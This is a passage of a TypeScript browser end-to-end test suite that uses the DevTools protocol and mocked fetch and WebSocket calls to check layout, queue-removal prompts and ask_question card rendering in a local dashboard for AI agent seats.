      assert.equal(
        new Set(wideFontTops.tops).size,
        1,
        `expected all 4 filter headings on 1 row under wider Linux-equivalent font at 1440px: ${JSON.stringify(wideFontTops)}`,
      );
      await cdp.screenshot("issue-1119-threads-1440-first-width");

      // Drag resizer all the way right to narrowest allowed desktop width (MIN_BOARD_THREADS_WIDTH = 480px)
      await cdp.eval(`(() => {
        const drawer = document.getElementById("board-threads-drawer");
        const resizer = document.getElementById("board-threads-resizer");
        const startX = Math.round(drawer.getBoundingClientRect().left + 2);
        resizer.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, cancelable: true, button: 0, pointerId: 11, clientX: startX }));
        resizer.dispatchEvent(new PointerEvent("pointermove", { bubbles: true, cancelable: true, pointerId: 11, clientX: startX + 600 }));
        resizer.dispatchEvent(new PointerEvent("pointerup", { bubbles: true, cancelable: true, pointerId: 11, clientX: startX + 600 }));
      })()`);
      const minWidthReport = await auditThreadsFilterHeadings("1440px-narrowest-480px-drawer");
      assert.equal(minWidthReport.drawerWidth, 480, "resizer must clamp to narrowest 480px width");
      await cdp.screenshot("issue-1119-threads-narrowest-480-width");

      // Stress-test 2- and 3-digit counts ("All 148", "Needs you 24", "Active 38", "Done 86") at narrowest 480px width
      // using a CSS ::after / synchronous DOM text + measurement pass so live WebSocket ticks cannot clobber mid-check
      const multiDigitReport = await cdp.eval<{
        labels: string[];
        overflowingButtons: string[];
        outsidePane: string[];
        overlaps: string[];
      }>(`(() => {
        const drawer = document.getElementById("board-threads-drawer").getBoundingClientRect();
        const pane = document.querySelector("#board-threads-drawer .btd-list-pane").getBoundingClientRect();
        const pills = Array.from(document.querySelectorAll("#tasks-status-pills .tasks-st-pill"));
        const texts = ["All 148", "Needs you 24", "Active 38", "Done 86"];
        pills.forEach((p, idx) => {
          if (texts[idx]) p.textContent = texts[idx];
        });
        const items = pills.map((btn) => {
          const br = btn.getBoundingClientRect();
          const range = document.createRange();
          range.selectNodeContents(btn);
          const tr = range.getBoundingClientRect();
          return {
            text: (btn.textContent ?? "").trim(),
            scrollW: btn.scrollWidth,
            clientW: btn.clientWidth,
            br: { left: br.left, right: br.right, top: br.top, bottom: br.bottom, width: br.width, height: br.height },
            tr: { left: tr.left, right: tr.right, top: tr.top, bottom: tr.bottom, width: tr.width, height: tr.height },
          };
        });
        const overflowingButtons = items
          .filter(
            (it) =>
              it.br.width <= 0 ||
              it.tr.width <= 0 ||
              it.scrollW > it.clientW + 1 ||
              it.tr.left < it.br.left - 1 ||
              it.tr.right > it.br.right + 1,
          )
          .map((it) => \`\${it.text} (\${it.scrollW}>\${it.clientW})\`);
        const outsidePane = items
          .filter(
            (it) =>
              it.br.left < pane.left - 0.5 ||
              it.br.right > pane.right + 0.5 ||
              it.br.left < drawer.left - 0.5 ||
              it.br.right > drawer.right + 0.5,
          )
          .map((it) => it.text);
        const overlaps = [];
        const rectsOverlap = (a, b) =>
          !(a.right <= b.left + 0.5 || b.right <= a.left + 0.5 || a.bottom <= b.top + 0.5 || b.bottom <= a.top + 0.5);
        for (let i = 0; i < items.length; i += 1) {
          for (let j = i + 1; j < items.length; j += 1) {
            if (rectsOverlap(items[i].br, items[j].br) || rectsOverlap(items[i].tr, items[j].tr)) {
              overlaps.push(\`\${items[i].text} <-> \${items[j].text}\`);
            }
          }
        }
        return { labels: items.map((it) => it.text), overflowingButtons, outsidePane, overlaps };
      })()`);
      assert.deepEqual(multiDigitReport.labels, [
        "All 148",
        "Needs you 24",
        "Active 38",
        "Done 86",
      ]);
      assert.deepEqual(multiDigitReport.overflowingButtons, []);
      assert.deepEqual(multiDigitReport.outsidePane, []);
      assert.deepEqual(multiDigitReport.overlaps, []);
      await cdp.screenshot("issue-1119-threads-narrowest-multi-digit");

      // Smallest side-by-side desktop window (901px) and narrow stacked mobile window (360px)
      for (const vw of [901, 360]) {
        await cdp.send("Emulation.setDeviceMetricsOverride", {
          width: vw,
          height: 800,
          deviceScaleFactor: 2,
          mobile: false,
        });
        await cdp.waitFor(`window.innerWidth === ${vw}`);
        await auditThreadsFilterHeadings(`viewport-${vw}px`);
      }

      // Zero-thread line (`starter`) at narrowest 480px drawer width in a 1440px window:
      // `Needs you 0` and `Active 0` do not overlap AND right-pane `NEW THREAD` stays on one unbroken line!
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor("window.innerWidth === 1440");
      await cdp.chooseLine("starter");
      await cdp.waitFor('document.getElementById("line-select").value === "starter"');
      await cdp.eval(`(() => {
        const drawer = document.getElementById("board-threads-drawer");
        if (drawer?.hidden) {
          document.getElementById("board-threads-btn")?.click();
        }
      })()`);
      await cdp.waitFor(
        '!document.getElementById("board-threads-drawer").hidden && (document.querySelector("#thread-head .eyebrow")?.textContent ?? "").trim() === "New thread"',
      );
      const starterReport = await auditThreadsFilterHeadings("starter-zero-threads-480px");
      assert.equal(starterReport.drawerWidth, 480);
      const emptyHeadAudit = await cdp.eval<{
        eyebrowText: string;
        eyebrowHeight: number;
        eyebrowAboveH2: boolean;
        h2AboveHint: boolean;
        fitsDetailPane: boolean;
      }>(`(() => {
        const detail = document.querySelector("#board-threads-drawer .btd-detail-pane").getBoundingClientRect();
        const eyebrow = document.querySelector("#thread-head .eyebrow");
        const h2 = document.querySelector("#thread-head h2");
        const hint = document.querySelector("#thread-head .hint");
        const er = eyebrow.getBoundingClientRect();
        const hr = h2.getBoundingClientRect();
        const pr = hint.getBoundingClientRect();
        return {
          eyebrowText: (eyebrow.textContent ?? "").trim(),
          eyebrowHeight: Math.round(er.height),
          eyebrowAboveH2: er.bottom <= hr.top + 1,
          h2AboveHint: hr.bottom <= pr.top + 1,
          fitsDetailPane:
            er.left >= detail.left &&
            er.right <= detail.right + 1 &&
            hr.right <= detail.right + 1 &&
            pr.right <= detail.right + 1,
        };
      })()`);
      assert.equal(emptyHeadAudit.eyebrowText, "New thread");
      assert.ok(
        emptyHeadAudit.eyebrowHeight <= 20,
        `NEW THREAD must render on a single unbroken line, got height ${emptyHeadAudit.eyebrowHeight}px: ${JSON.stringify(emptyHeadAudit)}`,
      );
      assert.equal(
        emptyHeadAudit.eyebrowAboveH2 && emptyHeadAudit.h2AboveHint,
        true,
        `empty thread header elements must stack vertically instead of squeezing side-by-side: ${JSON.stringify(emptyHeadAudit)}`,
      );
      assert.equal(
        emptyHeadAudit.fitsDetailPane,
        true,
        `empty thread header overflowed detail pane: ${JSON.stringify(emptyHeadAudit)}`,
      );
      await cdp.screenshot("issue-1119-zero-threads-new-thread-480-width");

      await cdp.click("#board-threads-close");
      await cdp.waitFor('document.getElementById("board-threads-drawer").hidden');

      // 4. At 1470px on `scale-fleet` (> 12 seats), opening ⌘K with empty input lists EVERY seat of `scale-fleet`.
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1470,
        height: 900,
        deviceScaleFactor: 2,
        mobile: false,
      });
      await cdp.waitFor("window.innerWidth === 1470");
      await cdp.chooseLine("scale-fleet");
      await cdp.waitFor(
        'document.getElementById("line-select").value === "scale-fleet" && document.querySelectorAll("#territory-graph [data-seat], #territory-graph [data-pool-prefix]").length >= 1',
      );
      await cdp.click("#quick-dispatch-btn");
      await cdp.waitFor(
        '!document.getElementById("cmd-palette").hidden && document.querySelectorAll("#pal-results .pal-res-row").length >= 15',
      );
      const scalePalette = await cdp.eval<{
        scaleRows: number;
        moreNote: string;
      }>(`(() => {
        const seatRows = Array.from(document.querySelectorAll("#pal-results .pal-res-row:not(.is-thread):not(.is-line)"));
        const scaleRows = seatRows.filter((r) =>
          (r.querySelector(".pal-line-chip")?.textContent ?? "").includes("scale-fleet"),
        ).length;
        const moreNote = (document.querySelector("#pal-results .pal-more-note")?.textContent ?? "").trim();
        return { scaleRows, moreNote };
      })()`);
      assert.ok(
        scalePalette.scaleRows >= 15,
        `expected all seats of scale-fleet (>=15) in empty-input ⌘K, got ${scalePalette.scaleRows}`,
      );
      assert.match(scalePalette.moreNote, /more on other lines/);
      await cdp.click("#pal-close-btn");
      await cdp.waitFor('document.getElementById("cmd-palette").hidden');

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("takes a single waiting message out of a seat's queue with 'No' focused by default, distinguishes remote vs local sender notices, and reports kept messages (#966)", async () => {
    const { cdp, targetId } = await openPage(`http://127.0.0.1:${demoPort}/`);
    try {
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor("document.querySelector('#territory-graph [data-seat=\"ui\"]') !== null");
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill").click();
        }
      })()`);
      await cdp.waitFor('document.querySelector("#triage-dock .triage-stack") === null');

      // 1. Open @ui on my-fleet: handed row has NO "Take out" button; queued row (from remote @orch) has "Take out"
      await cdp.clickReal('#territory-graph [data-seat="ui"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.querySelectorAll("#drawer-queue li.q-row").length >= 2',
      );
      const initialQueue = await cdp.eval<{
        handedAskBtns: number;
        queuedAskId: string | null;
      }>(`(() => {
        const handedBtns = document.querySelectorAll('#drawer-queue li.q-row[data-q-stage="handed"] [data-q-drop-ask]').length;
        const queuedBtn = document.querySelector('#drawer-queue li.q-row[data-q-stage="queued"] [data-q-drop-ask]');
        return {
          handedAskBtns: handedBtns,
          queuedAskId: queuedBtn ? queuedBtn.getAttribute("data-q-drop-ask") : null,
        };
      })()`);
      assert.equal(initialQueue.handedAskBtns, 0, "handed message must not offer Take out");
      assert.ok(initialQueue.queuedAskId, "queued message must offer Take out");

      // 2. Click "Take out": shows from whom, when, how it begins, and focuses "No, keep" first
      await cdp.click(`#drawer-queue [data-q-drop-ask="${initialQueue.queuedAskId}"]`);
      await cdp.waitFor(
        `document.querySelector('#drawer-queue [data-q-drop-confirm="${initialQueue.queuedAskId}"]') !== null`,
      );
      const promptState = await cdp.eval<{
        text: string;
        activeIsNo: boolean;
      }>(`(() => {
        const box = document.querySelector('#drawer-queue [data-q-drop-confirm="${initialQueue.queuedAskId}"]');
        const noBtn = document.querySelector('#drawer-queue [data-q-drop-no="${initialQueue.queuedAskId}"]');
        return {
          text: box?.textContent ?? "",
          activeIsNo: document.activeElement === noBtn,
        };
      })()`);
      assert.equal(promptState.activeIsNo, true, '"No, keep" must be focused at first');
      assert.ok(
        promptState.text.includes("From @orch") &&
          promptState.text.includes("ago") &&
          promptState.text.includes('Begins: "发布说明页对齐新样式"'),
        `unexpected confirmation summary: ${promptState.text}`,
      );

      // Clicking "No, keep" cancels without removing the queued message
      await cdp.click(`#drawer-queue [data-q-drop-no="${initialQueue.queuedAskId}"]`);
      await cdp.waitFor('document.querySelector("#drawer-queue [data-q-drop-confirm]") === null');
      assert.equal(
        await cdp.eval<boolean>(
          `document.querySelector('#drawer-queue [data-q-drop-ask="${initialQueue.queuedAskId}"]') !== null`,
        ),
        true,
        "message remains in queue after choosing No",
      );

      // 3. Re-open and confirm "Yes, take out": says "Taken out by you. @orch is on another computer and is not told."
      await cdp.click(`#drawer-queue [data-q-drop-ask="${initialQueue.queuedAskId}"]`);
      await cdp.waitFor(
        `document.querySelector('#drawer-queue [data-q-drop-yes="${initialQueue.queuedAskId}"]') !== null`,
      );
      await cdp.click(`#drawer-queue [data-q-drop-yes="${initialQueue.queuedAskId}"]`);
      await cdp.waitFor(
        "document.querySelector('#drawer-queue [data-q-drop-outcome=\"dropped\"]') !== null",
      );
      const remoteSenderOutcome = await cdp.eval<string>(
        'document.querySelector(\'#drawer-queue [data-q-drop-outcome="dropped"]\')?.textContent ?? ""',
      );
      assert.ok(
        remoteSenderOutcome.includes(
          "Taken out by you. @orch is on another computer and is not told.",
        ) && !/not delivered/i.test(remoteSenderOutcome),
        `expected remote-sender notice, got: ${remoteSenderOutcome}`,
      );

      // Wait for #drawer-lost to refresh and verify dropped record appears under "Taken out by you, last 24 hours"
      await cdp.waitFor(
        '(document.getElementById("drawer-lost")?.textContent ?? "").includes("Taken out by you, last 24 hours")',
      );
      await cdp.click("#drawer-close");
      await cdp.waitFor('document.getElementById("seat-drawer").hidden');

      // 4. Switch to solo-desk and open @review (queued message from local @lead -> "@lead is told.")
      await cdp.chooseLine("solo-desk");
      await cdp.waitFor(
        "document.querySelector('#territory-graph [data-seat=\"review\"]') !== null",
      );
      await cdp.clickReal('#territory-graph [data-seat="review"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && document.querySelector("#drawer-queue [data-q-drop-ask]") !== null',
      );
      const localAskId = await cdp.eval<string>(
        'document.querySelector("#drawer-queue [data-q-drop-ask]")?.getAttribute("data-q-drop-ask") ?? ""',
      );
      assert.ok(localAskId.length === 26);

      // First simulate a `kept` (`stage: "handed"`) race via one-shot fetch wrapper to verify the UI shows what the reply says
      await cdp.eval(`(() => {
        const origFetch = window.fetch;
        let intercepted = false;
        window.fetch = async function (input, init) {
          if (!intercepted && typeof init?.body === "string" && init.body.includes('"op":"queue.drop"')) {
            intercepted = true;
            window.fetch = origFetch;
            return new Response(
              JSON.stringify({ ok: true, result: { dropped: [], kept: [{ id: ${JSON.stringify(localAskId)}, stage: "handed" }] } }),
              { status: 200, headers: { "Content-Type": "application/json" } },
            );
          }
          return origFetch.apply(this, arguments);
        };
      })()`);
      await cdp.click(`#drawer-queue [data-q-drop-ask="${localAskId}"]`);
      await cdp.waitFor(
        `document.querySelector('#drawer-queue [data-q-drop-yes="${localAskId}"]') !== null`,
      );
      await cdp.click(`#drawer-queue [data-q-drop-yes="${localAskId}"]`);
      await cdp.waitFor(
        "document.querySelector('#drawer-queue [data-q-drop-outcome=\"kept\"]') !== null",
      );
      const keptOutcome = await cdp.eval<string>(
        'document.querySelector(\'#drawer-queue [data-q-drop-outcome="kept"]\')?.textContent ?? ""',
      );
      assert.ok(
        keptOutcome.includes("Not taken out: this message is in the session already."),
        `expected kept handed outcome, got: ${keptOutcome}`,
      );

      // Now actually drop it against the backend and verify "@lead is told."
      await cdp.click(`#drawer-queue [data-q-drop-ask="${localAskId}"]`);
      await cdp.waitFor(
        `document.querySelector('#drawer-queue [data-q-drop-yes="${localAskId}"]') !== null`,
      );
      await cdp.click(`#drawer-queue [data-q-drop-yes="${localAskId}"]`);
      await cdp.waitFor(
        "document.querySelector('#drawer-queue [data-q-drop-outcome=\"dropped\"]') !== null",
      );
      const localSenderOutcome = await cdp.eval<string>(
        'document.querySelector(\'#drawer-queue [data-q-drop-outcome="dropped"]\')?.textContent ?? ""',
      );
      assert.ok(
        localSenderOutcome.includes("Taken out by you. @lead is told.") &&
          !/not delivered/i.test(localSenderOutcome),
        `expected local-sender told outcome, got: ${localSenderOutcome}`,
      );

      assert.deepEqual(cdp.pageErrors, [], `Page errors: ${cdp.pageErrors.join("; ")}`);
      assert.deepEqual(cdp.consoleErrors, [], `Console errors: ${cdp.consoleErrors.join("; ")}`);
    } finally {
      await closePage(cdp, targetId);
    }
  });

  it("renders structured ask_question cards (0055 Enter session, No answer seen, draft preservation, truncated fallback), right jump rail, and unwrapped header/composer layout", async () => {
    const { cdp, targetId } = await openPage("about:blank");
    try {
      const unansweredAsk = JSON.stringify({
        questions: [
          {
            question: "Should we reset the staging cache before running migrations?",
            options: ["Yes", "No"],
          },
        ],
      });
      const answeredAsk = JSON.stringify({
        questions: [
          {
            question: "Should we preserve existing fold persistence across reconnects?",
            options: ["(Recommended) Yes, keep fold state", "Reset folds on reconnect"],
          },
        ],
      });
      const pendingAsk = JSON.stringify({
        questions: [
          {
            header: "Rollout",
            question: "Which target should receive this build first?",
            options: ["(Recommended) Desktop app local bundle", "Web UI preview only"],
            is_multi_select: false,
          },
          {
            header: "Checks",
            question: "Which checks should accompany the handoff?",
            multiSelect: true,
            options: [
              { label: "Browser E2E", description: "Full Chromium verification" },
              { label: "merge-tree check", description: "Verify clean merge with open UI PRs" },
            ],
          },
        ],
      });
      const longPlainReply = Array.from(
        { length: 18 },
        (_, i) => `Step ${i + 1}: verified transcript layout and turn jump rail geometry.`,
      ).join(" ");

      const mockEntries = [
        { at: "2026-12-28T08:55:00Z", kind: "user", text: "Check staging cache prompt." },
        {
          at: "2026-12-28T08:55:02Z",
          kind: "tool_call",
          tool: "ask_question",
          text: unansweredAsk,
        },
        { at: "2026-12-28T08:55:04Z", kind: "tool_result", text: "unrelated unnamed tool output" },
        { at: "2026-12-28T09:00:00Z", kind: "user", text: "Check header and composer layout." },
        {
          at: "2026-12-28T09:00:02Z",
          kind: "assistant",
          text: "Inspecting seat-drawer.js and app.css to map all header and composer constraints.",
        },
        {
          at: "2026-12-28T09:00:03Z",
          kind: "tool_call",
          tool: "read_file",
          text: "seat-drawer.js",
        },
        { at: "2026-12-28T09:00:04Z", kind: "tool_result", tool: "read_file", text: "ok" },
        { at: "2026-12-28T09:00:10Z", kind: "assistant", text: longPlainReply },
        {
          at: "2026-12-28T09:05:00Z",
          kind: "user",
          text: "Check fold persistence across reconnects.",
        },
        { at: "2026-12-28T09:05:02Z", kind: "tool_call", tool: "ask_question", text: answeredAsk },
        {
          at: "2026-12-28T09:05:15Z",
          kind: "tool_result",
          tool: "ask_question",
          text: "Yes, keep fold state",
        },
        {
          at: "2026-12-28T09:05:22Z",
          kind: "assistant",
          text: "Preserved fold keys across live stream updates.",
        },
        { at: "2026-12-28T09:10:00Z", kind: "user", text: "Prepare the release bundle." },
        { at: "2026-12-28T09:10:02Z", kind: "tool_call", tool: "read_file", text: "package.json" },
        { at: "2026-12-28T09:10:03Z", kind: "tool_result", tool: "read_file", text: "ok" },
        {
          at: "2026-12-28T09:10:06Z",
          kind: "tool_call",
          tool: "default_api:ask_question",
          text: pendingAsk,
        },
      ];

      await cdp.send("Page.addScriptToEvaluateOnNewDocument", {
        source: `(() => {
          const mockEntries = ${JSON.stringify(mockEntries)};
          window.__publishCalls = [];
          window.__enterCalls = [];
          window.__failNextPublish = false;
          const origFetch = window.fetch.bind(window);
          window.fetch = async (input, init) => {
            if (typeof init?.body === "string") {
              try {
                const parsed = JSON.parse(init.body);
                if (parsed?.op === "seat.enter") {
                  window.__enterCalls.push(parsed.params);
                }
                if (parsed?.op === "msg.publish") {
                  window.__publishCalls.push(parsed.params);
                  if (window.__failNextPublish) {
                    window.__failNextPublish = false;
                    return new Response(
                      JSON.stringify({
                        ok: false,
                        error: {
                          code: "unavailable",
                          message: "Could not deliver right now because the seat process is restarting; your draft is kept below.",
                        },
                      }),
                      { status: 200, headers: { "content-type": "application/json" } },
                    );
                  }
                }
              } catch {}
            }
            return origFetch(input, init);
          };
          window.__pushTxEntries = (entries) => {
            if (!window.__txWs || !window.__txFollowId) return;
            for (const entry of entries) {
              window.__txWs.dispatchEvent(new MessageEvent("message", {
                data: JSON.stringify({ type: "event", id: window.__txFollowId, event: { event: "entry", entry } }),
              }));
            }
          };
          const RealWS = window.WebSocket;
          window.WebSocket = class extends RealWS {
            send(frame) {
              try {
                const m = JSON.parse(frame);
                if (m.follow === "seat.transcript.follow" && m.params?.seat === "copy") {
                  const ws = this;
                  window.__txWs = ws;
                  window.__txFollowId = m.id;
                  setTimeout(() => {
                    ws.dispatchEvent(new MessageEvent("message", {
                      data: JSON.stringify({ type: "following", id: m.id, result: null }),
                    }));
                    for (const entry of mockEntries) {
                      ws.dispatchEvent(new MessageEvent("message", {
                        data: JSON.stringify({ type: "event", id: m.id, event: { event: "entry", entry } }),
                      }));
                    }
                    ws.dispatchEvent(new MessageEvent("message", {
                      data: JSON.stringify({ type: "event", id: m.id, event: { event: "synced" } }),
                    }));
                  }, 15);
                  return;
                }
              } catch {}
              super.send(frame);
            }
          };
        })();`,
      });

      await cdp.load(`http://127.0.0.1:${demoPort}/`);
      await cdp.send("Emulation.setDeviceMetricsOverride", {
        width: 1440,
        height: 900,
        deviceScaleFactor: 1,
        mobile: false,
      });
      await cdp.waitFor(
        'document.getElementById("status")?.classList.contains("on") && (document.getElementById("line-select")?.options.length ?? 0) > 0',
      );
      await cdp.chooseLine("my-fleet");
      await cdp.waitFor("document.querySelector('#territory-graph [data-seat=\"copy\"]') !== null");
      await cdp.eval(`(() => {
        if (document.querySelector("#triage-dock .triage-stack") !== null) {
          document.querySelector("#triage-dock .triage-pill")?.click();
        }
      })()`);

      await cdp.clickReal('#territory-graph [data-seat="copy"]');
      await cdp.waitFor(
        '!document.getElementById("seat-drawer").hidden && (document.getElementById("drawer-seat-name")?.textContent ?? "").includes("copy")',
      );
      await cdp.click("#drawer-tab-transcript");
      await cdp.waitFor(
        'document.querySelector("#drawer-tx-list .tx-ask-card.is-pending") !== null',
      );
      await cdp.drawerOpened();

      // 1. Header tabs stay single-line & top-right close button stays inside drawer bounds
      const headerAudit = await cdp.eval<{
        ovHeight: number;
        txHeight: number;
        closeInside: boolean;
        closeWidth: number;
      }>(`(() => {
        const drawer = document.getElementById("seat-drawer").getBoundingClientRect();
        const ov = document.getElementById("drawer-tab-overview").getBoundingClientRect();
        const tx = document.getElementById("drawer-tab-transcript").getBoundingClientRect();
        const close = document.getElementById("drawer-close").getBoundingClientRect();
        return {
          ovHeight: Math.round(ov.height),
          txHeight: Math.round(tx.height),
          closeInside: close.right <= drawer.right - 2 && close.left >= drawer.left,
          closeWidth: Math.round(close.width),
        };
      })()`);
      assert.ok(headerAudit.ovHeight <= 34 && headerAudit.txHeight <= 34);
      assert.equal(headerAudit.closeInside, true);
      assert.ok(headerAudit.closeWidth >= 26);

      // 2. Ask cards (unanswered vs answered vs pending + Decision 0055 note & Enter session) + jump rail
      const txAudit = await cdp.eval<{
        unansweredText: string;
        answeredCount: number;
        pendingInsideFold: boolean;
        pendingFootText: string;
        hasEnterBtn: boolean;
        railHidden: boolean;
        railDotCount: number;
        railAskDotCount: number;
      }>(`(() => {
        const list = document.getElementById("drawer-tx-list");
        const rail = document.getElementById("drawer-tx-rail");
        const unans = list.querySelector("details.tx-ask-card.is-unanswered");
        const pending = list.querySelector(".tx-ask-card.is-pending");
        return {
          unansweredText: unans?.textContent ?? "",
          answeredCount: list.querySelectorAll("details.tx-ask-card.is-answered").length,
          pendingInsideFold: list.querySelector("details.tx-fold .tx-ask-card.is-pending") !== null,
          pendingFootText: pending?.querySelector(".tx-ask-foot")?.textContent ?? "",
          hasEnterBtn: pending?.querySelector("button.tx-ask-enter-btn") !== null,
          railHidden: rail.hidden,
          railDotCount: rail.querySelectorAll(".tx-rail-dot").length,
          railAskDotCount: rail.querySelectorAll(".tx-rail-dot.is-ask").length,
        };
      })()`);
      assert.ok(txAudit.unansweredText.includes("No answer seen"), txAudit.unansweredText);
      assert.equal(txAudit.unansweredText.includes("Answered"), false);
      assert.equal(txAudit.answeredCount, 1);
      assert.equal(txAudit.pendingInsideFold, false);
      assert.equal(
        txAudit.pendingFootText,
        "This does not answer the question it is waiting for: enter the session for that.",
      );
      assert.equal(txAudit.hasEnterBtn, true);
      assert.equal(txAudit.railHidden, false);
      assert.equal(txAudit.railDotCount, 4);
      assert.equal(txAudit.railAskDotCount, 1);

      // Clicking Enter session on the card invokes seat.enter
      await cdp.eval(
        'document.getElementById("drawer-tx-list").scrollTop = document.getElementById("drawer-tx-list").scrollHeight',
      );
      await cdp.click(".tx-ask-card.is-pending button.tx-ask-enter-btn");
      await cdp.waitFor("window.__enterCalls.length === 1");

      // 3. Clicking ask options fills empty box without auto-sending, clears picks on Send,
      //    and never overwrites a user-edited draft
      await cdp.click(
        '.tx-ask-card.is-pending button.tx-ask-opt[data-ask-q="0"][data-ask-opt="0"]',
      );
      await cdp.waitFor(
        '(document.getElementById("drawer-compose-input")?.value ?? "").includes("Desktop app local bundle")',
      );
      assert.equal(await cdp.eval<number>("window.__publishCalls.length"), 0);
      assert.equal(
        await cdp.eval<number>(
          'document.querySelectorAll(".tx-ask-card.is-pending button.tx-ask-opt.is-picked").length',
        ),
        1,
      );

      // Sending clears the picked state so clicking the option again refills instead of un-picking
      await cdp.click("#drawer-compose-send");
      await cdp.waitFor(
        'window.__publishCalls.length === 1 && (document.getElementById("drawer-compose-input")?.value ?? "") === ""',
      );
      const postSendPicked = await cdp.eval<{ picked: number; pressed: string | null }>(`(() => {
        const btn = document.querySelector('.tx-ask-card.is-pending button.tx-ask-opt[data-ask-q="0"][data-ask-opt="0"]');
        return {
          picked: document.querySelectorAll(".tx-ask-card.is-pending button.tx-ask-opt.is-picked").length,
          pressed: btn?.getAttribute("aria-pressed") ?? null,
        };
      })()`);
      assert.equal(postSendPicked.picked, 0);
      assert.equal(postSendPicked.pressed, "false");

      await cdp.click(
        '.tx-ask-card.is-pending button.tx-ask-opt[data-ask-q="0"][data-ask-opt="0"]',
      );
      await cdp.waitFor(
        '(document.getElementById("drawer-compose-input")?.value ?? "").includes("Desktop app local bundle")',
      );
      assert.equal(
        await cdp.eval<number>(
          'document.querySelectorAll(".tx-ask-card.is-pending button.tx-ask-opt.is-picked").length',
        ),
        1,
      );

      // User manually edits draft -> clicking another option must NOT overwrite it
      await cdp.eval(`(() => {
        const inp = document.getElementById("drawer-compose-input");
        inp.value = "Keep my handwritten note";
        inp.dispatchEvent(new Event("input", { bubbles: true }));
      })()`);
      await cdp.click(
        '.tx-ask-card.is-pending button.tx-ask-opt[data-ask-q="0"][data-ask-opt="1"]',
      );
      assert.equal(
        await cdp.eval<string>('document.getElementById("drawer-compose-input").value'),
        "Keep my handwritten note",
        "clicking an ask option must not overwrite an existing user draft",
      );

      // 4. Long #drawer-compose-hint stays on its own row above footer without wrapping Send
      await cdp.eval("window.__failNextPublish = true");
      await cdp.click("#drawer-compose-send");
      await cdp.waitFor(
        '!document.getElementById("drawer-compose-hint").hidden && (document.getElementById("drawer-compose-hint").textContent ?? "").includes("Could not deliver right now")',
      );
      const composerAudit = await cdp.eval<{
        hintAboveFoot: boolean;
        sendAlignedWithAttach: boolean;
      }>(`(() => {
        const hr = document.getElementById("drawer-compose-hint").getBoundingClientRect();
        const fr = document.querySelector("#drawer-composer .drawer-compose-foot").getBoundingClientRect();
        const sr = document.getElementById("drawer-compose-send").getBoundingClientRect();
        const ar = document.getElementById("drawer-compose-attach").getBoundingClientRect();
        return {
          hintAboveFoot: hr.bottom <= fr.top + 2,
          sendAlignedWithAttach: Math.abs(sr.top - ar.top) <= 6,
        };
      })()`);
      assert.equal(composerAudit.hintAboveFoot, true);
      assert.equal(composerAudit.sendAlignedWithAttach, true);

      // 4b. Truncated (> 2 KiB) unparseable ask_question falls back to plain text while keeping
      //     status (Answered / Waiting in session), Decision 0055 warning, and Enter session
      const truncatedAnswered = `{"questions":[{"question":"Keep existing database migrations?","options":["${"Long migration detail ".repeat(110)}`;
      const truncatedPending = `{"questions":[{"question":"Choose deployment window for release?","options":["${"Long deployment window detail ".repeat(100)}`;
      await cdp.eval(
        `window.__pushTxEntries(${JSON.stringify([
          { at: "2026-12-28T09:12:00Z", kind: "user", text: "Check truncated answered." },
          {
            at: "2026-12-28T09:12:01Z",
            kind: "tool_call",
            tool: "ask_question",
            text: truncatedAnswered,
          },
          {
            at: "2026-12-28T09:12:05Z",
            kind: "tool_result",
            tool: "ask_question",
            text: "Keep migrations",
          },
          { at: "2026-12-28T09:15:00Z", kind: "user", text: "Check truncated pending." },
          {
            at: "2026-12-28T09:15:01Z",
            kind: "tool_call",
            tool: "AskUserQuestion",
            text: truncatedPending,
          },
        ])})`,
      );
      await cdp.waitFor(
        'document.querySelector("#drawer-tx-list .tx-ask-card.is-pending.is-fallback") !== null',
      );
      const fallbackAudit = await cdp.eval<{
        ansFallbackText: string;
        pendBadge: string;
        pendOptCount: number;
        pendFootText: string;
        hasEnterBtn: boolean;
        noHorizontalOverflow: boolean;
      }>(`(() => {
        const list = document.getElementById("drawer-tx-list");
        const ans = list.querySelector("details.tx-ask-card.is-answered.is-fallback");
        const pend = list.querySelector(".tx-ask-card.is-pending.is-fallback");
        return {
          ansFallbackText: ans?.textContent ?? "",
          pendBadge: pend?.querySelector(".tx-ask-badge")?.textContent ?? "",
          pendOptCount: pend?.querySelectorAll("button.tx-ask-opt").length ?? -1,
          pendFootText: pend?.querySelector(".tx-ask-foot")?.textContent ?? "",
          hasEnterBtn: pend?.querySelector("button.tx-ask-enter-btn") !== null,
          noHorizontalOverflow: list.scrollWidth <= list.clientWidth + 2,
        };
      })()`);
      assert.ok(fallbackAudit.ansFallbackText.includes("Answered"), fallbackAudit.ansFallbackText);
      assert.ok(
        fallbackAudit.ansFallbackText.includes("Keep migrations"),
        fallbackAudit.ansFallbackText,
      );
      assert.equal(fallbackAudit.pendBadge, "Waiting in session");
      assert.equal(fallbackAudit.pendOptCount, 0);
      assert.equal(
        fallbackAudit.pendFootText,
        "This does not answer the question it is waiting for: enter the session for that.",
      );
      assert.equal(fallbackAudit.hasEnterBtn, true);
      assert.equal(fallbackAudit.noHorizontalOverflow, true);

      await cdp.eval(
        'document.getElementById("drawer-tx-list").scrollTop = document.getElementById("drawer-tx-list").scrollHeight',
      );
      await cdp.click(".tx-ask-card.is-pending.is-fallback button.tx-ask-enter-btn");
      await cdp.waitFor("window.__enterCalls.length === 2");

      // 5. Narrow and crowded header layouts (long title + 6 action buttons incl. Threads (22))
      //    must keep tabs single-line and keep #drawer-close completely unclipped inside drawer
      await cdp.eval(`(() => {
        const nameEl = document.getElementById("drawer-seat-name");
        nameEl.textContent = '"Operations Coordinator Hub" (@router)';
        const actions = document.getElementById("drawer-actions");
        actions.replaceChildren();
